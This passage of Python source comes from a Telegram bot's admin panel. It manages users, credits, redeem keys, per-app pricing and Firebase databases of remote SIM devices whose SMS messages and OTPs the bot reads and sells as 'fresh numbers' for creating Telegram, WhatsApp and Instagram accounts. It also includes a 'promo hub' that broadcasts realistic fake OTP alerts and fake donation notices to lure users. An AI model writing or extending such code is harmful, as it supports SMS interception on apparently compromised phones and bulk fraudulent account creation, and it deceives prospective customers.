    quote_content = "\n".join(quote_lines)
    return f"{header}\n<blockquote expandable>{quote_content}</blockquote>"

def device_action_keyboard(dev_id: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("View Messages", callback_data=f"msgs:{dev_id}"), InlineKeyboardButton("Device Info", callback_data=f"info:{dev_id}")],
        [InlineKeyboardButton("Disconnect & Back", callback_data="home")],
    ])

def get_vip_denied_keyboard(chat_id: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("Redeem Key", callback_data="redeem_info")],
        [InlineKeyboardButton("Close", callback_data="close_msg")]
    ])

# ═══════════════════════════════════════════════════════
#  ADMIN PANEL BUILDER
# ═══════════════════════════════════════════════════════

def admin_panel_text(bot_token: str) -> str:
    users_db = all_users if bot_token == TOKEN else CLONES[bot_token]["users"]
    total    = len(users_db)
    verified = sum(1 for u in users_db.values() if u.get("verified"))
    unverified = total - verified
    total_otps = sum(u.get("otp_count", 0) for u in users_db.values())
    active_chats = len(chats_registry.get(bot_token, set()))
    
    total_cached = sum(len(v) for v in GLOBAL_DEVICE_CACHE.values())
    online_count = sum(1 for devs in GLOBAL_DEVICE_CACHE.values() for d in devs if d.status == "online" and d.has_sms)
    with_nums = sum(1 for devs in GLOBAL_DEVICE_CACHE.values() for d in devs if d.numbers)

    text = (
        f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
        f"<b>┃       🛡 ADMIN PANEL          ┃</b>\n"
        f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
        f"👥 <b>Total Users    :</b> <code>{total}</code>\n"
        f"✅ <b>Verified Users :</b> <code>{verified}</code>\n"
        f"⏳ <b>Unverified     :</b> <code>{unverified}</code>\n"
        f"📡 <b>Active Chats   :</b> <code>{active_chats}</code>\n"
        f"🏆 <b>Total OTP Views:</b> <code>{total_otps}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📱 <b>Total Devices  :</b> <code>{total_cached}</code>\n"
        f"📞 <b>Devices w/ SIM :</b> <code>{with_nums}</code>\n"
        f"🟢 <b>Online Working :</b> <code>{online_count}</code>\n"
    )
    try:
        t_nums, _, s_map = get_app_login_status_summary()
        tg_f = s_map.get("telegram", {}).get("fresh_count", 0)
        wa_f = s_map.get("whatsapp", {}).get("fresh_count", 0)
        ig_f = s_map.get("instagram", {}).get("fresh_count", 0)
        text += (
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📱 <b>Numbers App Status (Not Logged In):</b>\n"
            f"  • 🚀 <b>Telegram :</b> <code>{tg_f}</code> Fresh Numbers\n"
            f"  • 💩 <b>WhatsApp :</b> <code>{wa_f}</code> Fresh Numbers\n"
            f"  • 🌐 <b>Instagram:</b> <code>{ig_f}</code> Fresh Numbers\n"
        )
    except Exception:
        pass
    if bot_token == TOKEN:
        free_status = "ENABLED ✅ (3 Dev/Day, 30m)" if FREE_BOT_MODE else "DISABLED ❌ (Paid)"
        ref_req_summary = []
        for ak, r in APP_REFERRAL_REQ.items():
            if r > 0:
                ref_req_summary.append(f"{APP_NAMES.get(ak, ak)}: {r} Refs")
        ref_str = ", ".join(ref_req_summary) if ref_req_summary else "None (0 Refs)"

        text += (
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🔑 <b>Redeem Keys    :</b> <code>{len(REDEEM_KEYS)}</code>\n"
            f"🗄 <b>Firebase DBs   :</b> <code>{len(DATABASES)}</code>\n"
            f"🆓 <b>Free Bot Mode  :</b> <code>{free_status}</code>\n"
            f"🎁 <b>App Ref Limits :</b> <code>{ref_str}</code>\n"
            f"⚡ <b>Daily Free OTPs:</b> <code>{DAILY_FREE_APP_OTP_LIMIT} Free OTPs/day</code>\n"
        )
    text += f"━━━━━━━━━━━━━━━━━━━━━━━━━\n🕐 <i>Updated: {datetime.now(IST).strftime('%d %b %Y %I:%M %p')}</i>"
    return text

def keys_list_text() -> str:
    if not REDEEM_KEYS:
        return (
            f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
            f"<b>┃       🔑 REDEEM KEYS          ┃</b>\n"
            f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
            f"📭 <i>No keys generated yet.</i>\n\n"
            f"Use: <code>/gen RUPEES [USERS]</code>"
        )
    lines = [
        "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>",
        "<b>┃   🔑 REDEEM KEYS (Latest 20)  ┃</b>",
        "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n"
    ]
    for key, info in list(REDEEM_KEYS.items())[-20:]:
        used = len(info.get("used_by", []))
        lines.append(
            f"• <code>{key}</code>\n"
            f"   💰 ₹{info.get('credits', 0)} | 👥 {used}/{info.get('max_users', 0)} used"
        )
    return "\n".join(lines)

def build_admin_app_pricing_keyboard() -> InlineKeyboardMarkup:
    rows = []
    curr_row = []
    all_apps = list(APP_CONFIGS) + [
        {"key": ak, "name": ad["name"], "emoji": ad.get("emoji", "5474348994605891991")}
        for ak, ad in CUSTOM_APPS.items()
    ]
    for a in all_apps:
        k = a["key"]
        name = a["name"]
        cost = APP_COSTS.get(k, 0)
        lbl = f"{name}: {cost} Cr" if cost > 0 else f"{name}: FREE"
        curr_row.append(InlineKeyboardButton(lbl, callback_data=f"app_toggle_cost:{k}", icon_custom_emoji_id=a["emoji"]))
        if len(curr_row) == 2:
            rows.append(curr_row)
            curr_row = []
    if curr_row:
        rows.append(curr_row)
    rows.append([InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")])
    return InlineKeyboardMarkup(rows)

def build_admin_app_ref_limits_keyboard() -> InlineKeyboardMarkup:
    rows = []
    curr_row = []
    all_apps = list(APP_CONFIGS) + [
        {"key": ak, "name": ad["name"], "emoji": ad.get("emoji", "5474348994605891991")}
        for ak, ad in CUSTOM_APPS.items()
    ]
    for a in all_apps:
        k = a["key"]
        name = a["name"]
        refs = APP_REFERRAL_REQ.get(k, 0)
        lbl = f"{name}: {refs} Refs" if refs > 0 else f"{name}: 0 (Free)"
        curr_row.append(InlineKeyboardButton(lbl, callback_data=f"admin_app_ref_app:{k}", icon_custom_emoji_id=a.get("emoji", "5474348994605891991")))
        if len(curr_row) == 2:
            rows.append(curr_row)
            curr_row = []
    if curr_row:
        rows.append(curr_row)
    rows.append([InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")])
    return InlineKeyboardMarkup(rows)

def build_admin_ref_presets_keyboard(app_key: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("0 (No Refs)", callback_data=f"admin_set_ref_val:{app_key}:0"),
            InlineKeyboardButton("1 Ref", callback_data=f"admin_set_ref_val:{app_key}:1"),
            InlineKeyboardButton("2 Refs", callback_data=f"admin_set_ref_val:{app_key}:2"),
        ],
        [
            InlineKeyboardButton("3 Refs", callback_data=f"admin_set_ref_val:{app_key}:3"),
            InlineKeyboardButton("5 Refs", callback_data=f"admin_set_ref_val:{app_key}:5"),
            InlineKeyboardButton("10 Refs", callback_data=f"admin_set_ref_val:{app_key}:10"),
        ],
        [
            InlineKeyboardButton("✏️ Enter Custom Number", callback_data=f"admin_set_ref_custom:{app_key}", icon_custom_emoji_id="5474348994605891991", style="primary")
        ],
        [
            InlineKeyboardButton("🔙 Back to Referral Limits", callback_data="admin_app_ref_limits", icon_custom_emoji_id="5967619945532494648")
        ]
    ])

def build_admin_daily_free_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("1 OTP/Day", callback_data="admin_set_free_val:1"),
            InlineKeyboardButton("3 OTPs/Day", callback_data="admin_set_free_val:3"),
            InlineKeyboardButton("5 OTPs/Day", callback_data="admin_set_free_val:5"),
        ],
        [
            InlineKeyboardButton("10 OTPs/Day", callback_data="admin_set_free_val:10"),
            InlineKeyboardButton("20 OTPs/Day", callback_data="admin_set_free_val:20"),
            InlineKeyboardButton("50 OTPs/Day", callback_data="admin_set_free_val:50"),
        ],
        [
            InlineKeyboardButton("✏️ Enter Custom Limit", callback_data="admin_set_free_limit_custom", icon_custom_emoji_id="5474348994605891991", style="primary")
        ],
        [
            InlineKeyboardButton("🔙 Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
        ]
    ])

def build_admin_services_stock_keyboard() -> InlineKeyboardMarkup:
    rows = []
    curr_row = []
    all_apps = list(APP_CONFIGS) + [
        {"key": ak, "name": ad["name"], "emoji": ad.get("emoji", "5474348994605891991")}
        for ak, ad in CUSTOM_APPS.items()
    ]
    for a in all_apps:
        k = a["key"]
        name = a["name"]
        is_disabled = (k in DISABLED_APPS)
        status_icon = "🔴" if is_disabled else "🟢"
        status_txt = "OFF" if is_disabled else "ON"
        lbl = f"{status_icon} {name} ({status_txt})"
        curr_row.append(InlineKeyboardButton(lbl, callback_data=f"admin_toggle_stock:{k}", icon_custom_emoji_id=a.get("emoji", "5474348994605891991")))
        if len(curr_row) == 2:
            rows.append(curr_row)
            curr_row = []
    if curr_row:
        rows.append(curr_row)
    rows.append([
        InlineKeyboardButton("🟢 Enable All (In Stock)", callback_data="admin_stock_enable_all", icon_custom_emoji_id="5350722806281676158"),
        InlineKeyboardButton("🔙 Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
    ])
    return InlineKeyboardMarkup(rows)

def admin_services_stock_text() -> str:
    disabled_names = [APP_NAMES.get(k, k) for k in DISABLED_APPS]
    disabled_str = ", ".join(disabled_names) if disabled_names else "None (All services in stock & active!)"
    return (
        f'<tg-emoji emoji-id="5866355487255039002">⚡</tg-emoji> <b>SERVICES STOCK &amp; AVAILABILITY CONTROL</b>\n'
        f"━━━━━━━━━━━━━━━━━━\n"
        f"Toggle availability of any OTP service. When disabled, users clicking it receive an English out-of-stock message!\n\n"
        f"• <b>🟢 ON:</b> Active (Users can request numbers)\n"
        f"• <b>🔴 OFF:</b> Out of Stock (Disabled for users)\n\n"
        f"🚫 <b>Currently Out of Stock:</b> <code>{disabled_str}</code>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"👇 <i>Tap any service below to toggle stock ON/OFF:</i>"
    )

def build_admin_promo_hub_keyboard() -> InlineKeyboardMarkup:
    status_str = "🟢 Active (ON)" if AUTO_PROMO_ENABLED else "🔴 Paused (OFF)"
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("⚡ Instant Random Promo", callback_data="admin_promo_instant", icon_custom_emoji_id="5215565820473684787", style="primary"),
            InlineKeyboardButton("🎯 Pick App Promo", callback_data="admin_fake_otp_menu", icon_custom_emoji_id="5474348994605891991", style="primary")
        ],
        [
            InlineKeyboardButton("⭐ Star Hype Promo", callback_data="admin_fake_hype_menu", icon_custom_emoji_id="5368689436164923360", style="primary"),
            InlineKeyboardButton(f"Auto Promo: {status_str}", callback_data="admin_promo_toggle_auto", icon_custom_emoji_id="5370715282044100355", style="primary")
        ],
        [
            InlineKeyboardButton(f"⏱ Interval: {AUTO_PROMO_INTERVAL_MINS}m", callback_data="admin_promo_interval_menu", icon_custom_emoji_id="5215394081911351762", style="primary"),
            InlineKeyboardButton("✏️ Set Group/Channel ID", callback_data="admin_promo_set_group", icon_custom_emoji_id="5411231181721070461", style="primary")
        ],
        [
            InlineKeyboardButton("🔙 Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
        ]
    ])

def admin_promo_hub_text() -> str:
    status_str = "🟢 <b>ACTIVE (Broadcasting automatically)</b>" if AUTO_PROMO_ENABLED else "🔴 <b>PAUSED (Broadcasting stopped)</b>"
    return (
        f'<tg-emoji emoji-id="5215565820473684787">📢</tg-emoji> <b>PROMO &amp; LOG GROUP CONTROL HUB</b>\n'
        f"━━━━━━━━━━━━━━━━━━\n"
        f"🎯 <b>Target Log Group:</b> <code>{OTP_LOG_GROUP_ID}</code>\n"
        f"🔄 <b>Auto-Promo Broadcaster:</b> {status_str}\n"
        f"⏱ <b>Broadcast Interval:</b> <code>Every {AUTO_PROMO_INTERVAL_MINS} minutes</code>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"• <b>Instant Random Promo:</b> Immediately send a realistic fake OTP to log group\n"
        f"• <b>Pick App Promo:</b> Choose Telegram, WhatsApp, Jio, etc. and tag user\n"
        f"• <b>Star Hype:</b> Send VIP Star donation hype notification\n"
        f"• <b>Auto Promo:</b> Automatically broadcasts alerts at set intervals 24/7\n\n"
        f"👇 <i>Use the control buttons below:</i>"
    )

def build_admin_promo_interval_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("5 Minutes", callback_data="admin_promo_set_interval:5"),
            InlineKeyboardButton("10 Minutes", callback_data="admin_promo_set_interval:10"),
            InlineKeyboardButton("15 Minutes", callback_data="admin_promo_set_interval:15"),
        ],
        [
            InlineKeyboardButton("30 Minutes", callback_data="admin_promo_set_interval:30"),
            InlineKeyboardButton("45 Minutes", callback_data="admin_promo_set_interval:45"),
            InlineKeyboardButton("60 Minutes", callback_data="admin_promo_set_interval:60"),
        ],
        [
            InlineKeyboardButton("🔙 Back to Promo Hub", callback_data="admin_promo_hub", icon_custom_emoji_id="5967619945532494648")
        ]
    ])

def build_leaderboard_text_and_kb(bot_token: str, chat_id: int) -> tuple[str, InlineKeyboardMarkup]:
    users_db = all_users if bot_token == TOKEN else CLONES.get(bot_token, {}).get("users", {})
    sorted_users = sorted(users_db.items(), key=lambda x: (x[1].get("referrals", 0), x[1].get("lifetime_referrals", 0)), reverse=True)
    top_10 = sorted_users[:10]

    all_apps = list(APP_CONFIGS) + [
        {"key": ak, "name": ad["name"], "emoji": ad.get("emoji", "5474348994605891991")}
        for ak, ad in CUSTOM_APPS.items()
    ]
    app_stats = []
    total_accounts = 0
    for a in all_apps:
        ak = a["key"]
        aname = a["name"]
        eid, char = APP_EMOJIS.get(ak, ("5474348994605891991", "📱"))
        cnt = max(APP_OTP_COUNTS.get(ak, 0), len(USED_APP_NUMBERS.get(ak, set())))
        total_accounts += cnt
        app_stats.append((cnt, aname, eid, char, ak))

    app_stats.sort(key=lambda x: x[0], reverse=True)

    app_lines = []
    for cnt, aname, eid, char, ak in app_stats:
        status_badge = " <i>(Out of Stock)</i>" if ak in DISABLED_APPS else ""
        app_lines.append(f'<tg-emoji emoji-id="{eid}">{char}</tg-emoji> <b>{aname}:</b> <code>{cnt:,} accounts</code>{status_badge}')

    user_lines = []
    for i, (uid, info) in enumerate(top_10, 1):
        uname = html.escape(info.get("name", f"User_{str(uid)[-4:]}"))
        refs = info.get("referrals", 0)
        medal = "🥇" if i == 1 else "🥈" if i == 2 else "🥉" if i == 3 else f"{i}."
        user_lines.append(f"{medal} <b>{uname}</b> — <code>{refs} Referrals</code>")

    if not user_lines:
        user_lines.append("<i>No referral activity recorded yet.</i>")

    apps_block = "\n".join(app_lines)
    users_block = "\n".join(user_lines)

    text = (
        f'<tg-emoji emoji-id="5312160339335347417">🏆</tg-emoji> <b>LEADERBOARD &amp; APP STATISTICS</b>\n'
        f"━━━━━━━━━━━━━━━━━━\n"
        f'<tg-emoji emoji-id="5411231181721070461">🌐</tg-emoji> <b>Total Accounts Created:</b> <code>{total_accounts:,} Accounts</code>\n'
        f"━━━━━━━━━━━━━━━━━━\n\n"
        f'<tg-emoji emoji-id="5474348994605891991">📱</tg-emoji> <b>Accounts Created Per App:</b>\n'
        f"{apps_block}\n\n"
        f'<tg-emoji emoji-id="5411231181721070461">🎁</tg-emoji> <b>Top 10 Referrers:</b>\n'
        f"{users_block}\n"
        f"━━━━━━━━━━━━━━━━━━"
    )
    kb = InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🔄 Refresh Stats", callback_data="leaderboard_refresh", icon_custom_emoji_id="5370715282044100355"),
            InlineKeyboardButton("📱 Get Number", callback_data="app_menu", icon_custom_emoji_id="5474348994605891991")
        ],
        [
            InlineKeyboardButton("Back to Menu", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")
        ]
    ])
    return text, kb

def render_admin_user_card(target_id: int) -> tuple[str, InlineKeyboardMarkup]:
    target_id = int(target_id)
    u_info = all_users.get(target_id) or all_users.get(str(target_id))
    if not u_info:
        return (
            f"❌ User <code>{target_id}</code> was not found in the bot database.",
            InlineKeyboardMarkup([[InlineKeyboardButton("Back to User List", callback_data="admin_users"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]])
        )

    uname = html.escape(u_info.get("name", "Unknown"))
    username = f"@{u_info.get('username')}" if u_info.get("username") else "No Username"
    joined = u_info.get("joined_at", "Unknown")
    is_ban = u_info.get("banned", False)
    is_ver = u_info.get("verified", False)
    refs = u_info.get("referrals", 0)
    coins = u_info.get("coins", 0)

    # Bots created by user
    bots_rec = u_info.get("bots_created", 0)
    user_clones = [c.get("username", "bot") for c in CLONES.values() if str(c.get("creator")) == str(target_id)]
    total_bots = max(bots_rec, len(user_clones))
    clone_info = f"\n• <b>Clones:</b> {', '.join('@' + u for u in user_clones)}" if user_clones else ""

    status_badge = "🚫 Banned" if is_ban else ("✅ Verified" if is_ver else "⏳ Unverified")

    text = (
        f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
        f'<b>┃       👤 USER DETAILS &amp; STATS     ┃</b>\n'
        f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
        f"👤 <b>Name:</b> <b>{uname}</b>\n"
        f"🔗 <b>Username:</b> {username}\n"
        f"🆔 <b>User ID:</b> <code>{target_id}</code>\n"
        f"📅 <b>Joined:</b> <code>{joined}</code>\n"
        f"🛡 <b>Status:</b> <b>{status_badge}</b>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"🎁 <b>Current Referrals :</b> <code>{refs} Referrals</code>\n"
        f"🤖 <b>Bots Created      :</b> <code>{total_bots} Bots</code>{clone_info}\n"
        f"💰 <b>Wallet Credits    :</b> <code>{coins} Credits</code>\n"
        f"━━━━━━━━━━━━━━━━━━"
    )

    ban_text = "Unban User" if is_ban else "Ban User"
    kb = InlineKeyboardMarkup([
        [
            InlineKeyboardButton("❌ Remove Referrals (0)", callback_data=f"adm_clearref:{target_id}", style="danger"),
            InlineKeyboardButton("✏️ Set Referrals", callback_data=f"adm_setref_p:{target_id}", style="primary")
        ],
        [
            InlineKeyboardButton("💸 Clear Credits (0)", callback_data=f"adm_clearcredit_u:{target_id}", style="danger"),
            InlineKeyboardButton("💰 Set Credits", callback_data=f"adm_setcredit_p:{target_id}", style="primary")
        ],
        [
            InlineKeyboardButton(ban_text, callback_data=f"adm_toggleban:{target_id}", style="danger" if not is_ban else "primary"),
            InlineKeyboardButton("🔍 Search Another ID", callback_data="admin_search_user", style="primary")
        ],
        [
            InlineKeyboardButton("Back to User List", callback_data="admin_users"),
            InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")
        ]
    ])
    return text, kb

def build_admin_top_referrals_view(bot_token: str) -> tuple[str, InlineKeyboardMarkup]:
    users_db = all_users if bot_token == TOKEN else CLONES.get(bot_token, {}).get("users", {})
    sorted_users = sorted(
        users_db.items(),
        key=lambda x: (int(x[1].get("referrals", 0) or 0), int(x[1].get("lifetime_referrals", 0) or 0)),
        reverse=True
    )
    top_10 = sorted_users[:10]
    total_refs = sum(int(u.get("referrals", 0) or 0) for u in users_db.values())
    total_users_count = len(users_db)

    user_lines = []
    kb_rows = []
    for i, (raw_uid, info) in enumerate(top_10, 1):
        try:
            uid = int(raw_uid)
        except Exception:
            uid = raw_uid
        uname = html.escape(str(info.get("name", f"User_{str(uid)[-4:]}")))
        u_name_tag = f"@{info.get('username')}" if info.get("username") else "No Username"
        refs = int(info.get("referrals", 0) or 0)
        coins = int(info.get("coins", 0) or 0)
        is_ban = info.get("banned", False)
        ban_tag = " [🚫 Banned]" if is_ban else ""
        medal = "🥇" if i == 1 else "🥈" if i == 2 else "🥉" if i == 3 else f"<b>#{i}</b>"

        user_lines.append(
            f"{medal} <b>{uname}</b> ({u_name_tag}){ban_tag}\n"
            f"   🆔 ID: <code>{uid}</code> | 🎁 <b>{refs} Referrals</b> | 💰 {coins} Cr"
        )
        btn_label = f"#{i} {uname[:10]} ({refs} Refs)"
        kb_rows.append([
            InlineKeyboardButton(f"👤 Manage {btn_label}", callback_data=f"adm_viewuser:{uid}", icon_custom_emoji_id="5411231181721070461")
        ])

    if not user_lines:
        user_lines.append("<i>No referral data recorded yet in the database.</i>")

    users_block = "\n\n".join(user_lines)

    text = (
        f'<tg-emoji emoji-id="5312160339335347417">🏆</tg-emoji> <b>TOP 10 REFERRALS — ADMIN LEADERBOARD</b>\n'
        f"━━━━━━━━━━━━━━━━━━\n"
        f"📊 <b>Total Registered Users:</b> <code>{total_users_count:,} Users</code>\n"
        f"🎁 <b>Total Active Referrals:</b> <code>{total_refs:,} Referrals</code>\n"
        f"━━━━━━━━━━━━━━━━━━\n\n"
        f"{users_block}\n\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"<i>💡 Tap any user button below to edit their referrals, add/deduct credits, or view details.</i>"
    )

    kb_rows.append([
        InlineKeyboardButton("🔄 Refresh Top 10", callback_data="admin_top_referrals", icon_custom_emoji_id="5370715282044100355"),
        InlineKeyboardButton("👥 User List", callback_data="admin_users", icon_custom_emoji_id="5424789543071002927")
    ])
    kb_rows.append([
        InlineKeyboardButton("🔙 Back to Admin Panel", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
    ])

    return text, InlineKeyboardMarkup(kb_rows)

def build_admin_firebase_menu(bot_token: str) -> tuple[str, InlineKeyboardMarkup]:
    total_dbs = len(DATABASES)
    total_cached = sum(len(v) for v in GLOBAL_DEVICE_CACHE.values())
    online_count = sum(1 for devs in GLOBAL_DEVICE_CACHE.values() for d in devs if d.status == "online" and d.has_sms)
    with_nums = sum(1 for devs in GLOBAL_DEVICE_CACHE.values() for d in devs if d.numbers)
    
    text = (
        f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
        f'<b>┃       <tg-emoji emoji-id="5424972470023104089">🔥</tg-emoji> FIREBASE MANAGER        ┃</b>\n'
        f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
        f"🗄 <b>Total Databases :</b> <code>{total_dbs}</code>\n"
        f"📱 <b>Total Devices   :</b> <code>{total_cached:,}</code>\n"
        f"🟢 <b>Online Working   :</b> <code>{online_count:,}</code>\n"
        f"📞 <b>Devices w/ SIM   :</b> <code>{with_nums:,}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<i>Select an operation below to manage Firebase instances:</i>"
    )
    kb = InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🗄 View All DBs", callback_data="admin_dblist", icon_custom_emoji_id="5208573502046610594", style="primary"),
            InlineKeyboardButton("➕ Add Firebase DB", callback_data="admin_add_firebase", icon_custom_emoji_id="5474348994605891991", style="primary")
        ],
        [
            InlineKeyboardButton("🧹 Clean Dead DBs", callback_data="admin_cleandead", icon_custom_emoji_id="5370715282044100355", style="primary"),
            InlineKeyboardButton("💾 Export All DBs", callback_data="admin_export_dbs", icon_custom_emoji_id="5208573502046610594", style="primary")
        ],
        [
            InlineKeyboardButton("🗑 Delete Device", callback_data="admin_deldevice", icon_custom_emoji_id="5967619945532494648", style="danger"),
            InlineKeyboardButton("📱 Linked Devices", callback_data="home", icon_custom_emoji_id="5368689436164923360", style="primary")
        ],
        [
            InlineKeyboardButton("⚠️ Clear All DBs", callback_data="admin_cleardbs", icon_custom_emoji_id="5967619945532494648", style="danger")
        ],
        [
            InlineKeyboardButton("🔙 Back to Admin Panel", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
        ]
    ])
    return text, kb


def build_admin_credit_menu(bot_token: str) -> tuple[str, InlineKeyboardMarkup]:
    users_db = all_users if bot_token == TOKEN else CLONES.get(bot_token, {}).get("users", {})
    total_credits = sum(int(u.get("coins", 0) or 0) for u in users_db.values())
    users_with_credit = sum(1 for u in users_db.values() if int(u.get("coins", 0) or 0) > 0)
    total_keys = len(REDEEM_KEYS)
    used_keys = sum(1 for k in REDEEM_KEYS.values() if k.get("used_by"))
    
    text = (
        f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
        f'<b>┃       <tg-emoji emoji-id="5408854995359524419">💰</tg-emoji> CREDIT &amp; WALLET SYSTEM   ┃</b>\n'
        f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
        f"💎 <b>Total Credits in Bot:</b> <code>₹{total_credits:,}</code>\n"
        f"👥 <b>Users With Credits  :</b> <code>{users_with_credit:,} Users</code>\n"
        f"🔑 <b>Active Redeem Keys  :</b> <code>{total_keys}</code> (<code>{used_keys}</code> used)\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<i>Manage user wallet balances, redeem keys, and app costs:</i>"
    )
    kb = InlineKeyboardMarkup([
        [
            InlineKeyboardButton("💵 Give Credits / Rupees", callback_data="admin_givecredit", icon_custom_emoji_id="5408854995359524419", style="primary"),
            InlineKeyboardButton("💸 Clear User Credits", callback_data="admin_clearcredit", icon_custom_emoji_id="5967619945532494648", style="danger")
        ],
        [
            InlineKeyboardButton("🔑 Generate Key", callback_data="admin_keygen", icon_custom_emoji_id="5812140282581357069", style="primary"),
            InlineKeyboardButton("📜 Keys List", callback_data="admin_keys", icon_custom_emoji_id="5208573502046610594", style="primary")
        ],
        [
            InlineKeyboardButton("🏷 App Pricing & Costs", callback_data="admin_app_pricing", icon_custom_emoji_id="5408854995359524419", style="primary")
        ],
        [
            InlineKeyboardButton("🔙 Back to Admin Panel", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
        ]
    ])
    return text, kb


def build_admin_stats_menu(bot_token: str) -> tuple[str, InlineKeyboardMarkup]:
    users_db = all_users if bot_token == TOKEN else CLONES.get(bot_token, {}).get("users", {})
    total_users = len(users_db)
    verified = sum(1 for u in users_db.values() if u.get("verified"))
    total_otps = sum(int(u.get("otp_count", 0) or 0) for u in users_db.values())
    total_cached = sum(len(v) for v in GLOBAL_DEVICE_CACHE.values())
    online_count = sum(1 for devs in GLOBAL_DEVICE_CACHE.values() for d in devs if d.status == "online" and d.has_sms)
    
    text = (
        f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
        f'<b>┃       <tg-emoji emoji-id="5042290883949495533">📊</tg-emoji> STATISTICS &amp; ANALYTICS  ┃</b>\n'
        f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
        f"👥 <b>Total Users    :</b> <code>{total_users:,}</code>\n"
        f"✅ <b>Verified Users :</b> <code>{verified:,}</code>\n"
        f"🏆 <b>Total OTP Views:</b> <code>{total_otps:,}</code>\n"
        f"📱 <b>Total Devices  :</b> <code>{total_cached:,}</code>\n"
        f"🟢 <b>Online Devices :</b> <code>{online_count:,}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<i>Select detailed statistics view:</i>"
    )
    kb = InlineKeyboardMarkup([
        [
            InlineKeyboardButton("📈 Bot Engine Status", callback_data="cmd_status", icon_custom_emoji_id="5042290883949495533", style="primary"),
            InlineKeyboardButton("📱 Numbers App Status", callback_data="admin_app_status:overview", icon_custom_emoji_id="5866355487255039002", style="primary")
        ],
        [
            InlineKeyboardButton("🏆 Top 10 Referrals", callback_data="admin_top_referrals", icon_custom_emoji_id="5312160339335347417", style="primary"),
            InlineKeyboardButton("⚡ Stock & App Counts", callback_data="admin_services_stock", icon_custom_emoji_id="5208573502046610594", style="primary")
        ],
        [
            InlineKeyboardButton("🌐 Public Leaderboard", callback_data="leaderboard_refresh", icon_custom_emoji_id="5312160339335347417", style="primary")
        ],
        [
            InlineKeyboardButton("🔙 Back to Admin Panel", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
        ]
    ])
    return text, kb


def build_admin_users_menu(bot_token: str) -> tuple[str, InlineKeyboardMarkup]:
    users_db = all_users if bot_token == TOKEN else CLONES.get(bot_token, {}).get("users", {})
    total_users = len(users_db)
    verified = sum(1 for u in users_db.values() if u.get("verified"))
    unverified = total_users - verified
    banned = sum(1 for u in users_db.values() if u.get("banned"))
    
    text = (
        f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
        f'<b>┃       <tg-emoji emoji-id="5424789543071002927">👥</tg-emoji> USER MANAGEMENT       ┃</b>\n'
        f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
        f"👥 <b>Total Users   :</b> <code>{total_users:,}</code>\n"
        f"✅ <b>Verified Users:</b> <code>{verified:,}</code>\n"
        f"⏳ <b>Unverified    :</b> <code>{unverified:,}</code>\n"
        f"🚫 <b>Banned Users  :</b> <code>{banned:,}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<i>Search users by ID/username, manage referrals, credits, or bans:</i>"
    )
    kb = InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🔍 Search User (ID / @User)", callback_data="admin_search_user", icon_custom_emoji_id="5039649904264217620", style="primary"),
            InlineKeyboardButton("👥 User List", callback_data="admin_users", icon_custom_emoji_id="5424789543071002927", style="primary")
        ],
        [
            InlineKeyboardButton("🚫 Ban User", callback_data="admin_ban_user", icon_custom_emoji_id="5967619945532494648", style="danger"),
            InlineKeyboardButton("✅ Unban User", callback_data="admin_unban_user", icon_custom_emoji_id="5384072540140365037", style="primary")
        ],
        [
